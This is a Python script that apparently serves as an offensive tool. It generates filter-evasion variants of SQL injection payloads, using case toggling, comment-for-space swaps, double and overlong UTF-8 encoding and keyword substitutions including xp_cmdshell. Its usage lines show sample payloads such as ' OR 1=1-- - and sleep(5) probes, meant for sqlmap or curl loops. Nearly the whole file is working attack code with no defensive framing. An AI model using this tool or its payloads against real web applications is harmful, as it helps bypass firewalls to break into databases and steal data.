#!/usr/bin/env python3
"""Generate WAF tamper variants for SQLi payloads.

Outputs a plain list of payloads (one per line), ready for:
  sqlmap --tamper custom  (via wrapper) or curl/bash loops.

Usage:
  python3 tamper_list_gen.py "' OR 1=1-- -"
  python3 tamper_list_gen.py --urlencode "' UNION SELECT NULL--"
  python3 tamper_list_gen.py --json "' OR sleep(5)-- -"
"""
import argparse
import json
import sys
from urllib.parse import quote

# Keyword substitutions used by the 'keyword' tamper
KEYWORD_SUBS = {
    "SELECT": ["sElEcT", "SELEcT", "%53ELECT"],
    "UNION": ["uNiOn", "UNion", "%55NION"],
    "OR": ["oR", "||"],
    "AND": ["aNd", "&&"],
    "FROM": ["fRoM", "FRom"],
    "WHERE": ["wHeRe", "WHEre"],

    "INFORMATION_SCHEMA": ["iNFORMATION_ScHEMA", "INFORMATION_SchEMA"],
    "CONCAT": ["cOnCaT", "CONcat"],
    "EXEC": ["eXeC", "EXec"],
    "EXECUTE": ["eXeCute"],
    "xp_cmdshell": ["xp_cmdshelL", "xP_CMDSHELL"],
}


def space2comment(p):
    """Replace spaces with SQL comments (classic space2comment)."""
    out = p.replace(" ", "/**/")
    # also break /**/ inside comment chars to avoid self-mangling
    return out


def double_encode(p):
    """Percent-encode then encode again: s -> %25s form."""
    once = quote(p, safe="")
    return once.replace("%", "%25")


def unicode_tamper(p):
    """Insert unicode/fullwidth homoglyph variants of common chars."""
    swaps = {"'": "%C0%A7", '"': "%C0%A2", " ": "%C0%A0", "=": "%C0%9D"}
    v = p
    for k, enc in swaps.items():
        v = v.replace(k, enc)
    return v


def case_tamper(p):
    """Alternate case of letters (SeLeCt style)."""
    out = []
    toggle = False
    for ch in p:
        if ch.isalpha():
            out.append(ch.upper() if toggle else ch.lower())
            toggle = not toggle
        else:
            out.append(ch)
    return "".join(out)


def keyword_tamper(p):
    """Generate one variant per keyword substitution applied."""
    variants = []
    for kw, subs in KEYWORD_SUBS.items():
        for s in subs:
            if kw.lower() in p.lower():
                variants.append(_replace_ci(p, kw, s))
    return [v for v in variants if v != p]


def _replace_ci(text, old, new):
    """Case-insensitive replace preserving rest of string."""
    low = text.lower()
    o = old.lower()
    idx = low.find(o)
    while idx != -1:
        return text[:idx] + new + text[idx + len(old):]
    return text


def url_encode(p):
    return quote(p, safe="")


def generate(payload):
    """Return list of all tamper variants of payload."""
    variants = []
    seen = set()

    def add(v):
        if v and v not in seen:
            seen.add(v)
            variants.append(v)

    add(payload)
    add(space2comment(payload))
    add(space2comment(payload).replace("/**/", "/**//**/"))  # double comment
    add(double_encode(payload))
    add(unicode_tamper(payload))
    add(case_tamper(payload))
    add(url_encode(payload))
    for v in keyword_tamper(payload):
        add(v)
    # combos: space2comment + case
    add(case_tamper(space2comment(payload)))
    add(url_encode(space2comment(payload)))
    return variants


def main():
    ap = argparse.ArgumentParser(description="Generate SQLi tamper variants")
    ap.add_argument("payload", help="payload string (quote it)")
    ap.add_argument("--urlencode", action="store_true", help="also URL-encode all outputs")
    ap.add_argument("--json", action="store_true", help="output JSON array instead of lines")
    args = ap.parse_args()

    variants = generate(args.payload)
    if args.urlencode:
        variants = [url_encode(v) for v in variants]

    if args.json:
        print(json.dumps(variants, indent=2))
    else:
        print("\n".join(variants))


if __name__ == "__main__":
    sys.exit(main())
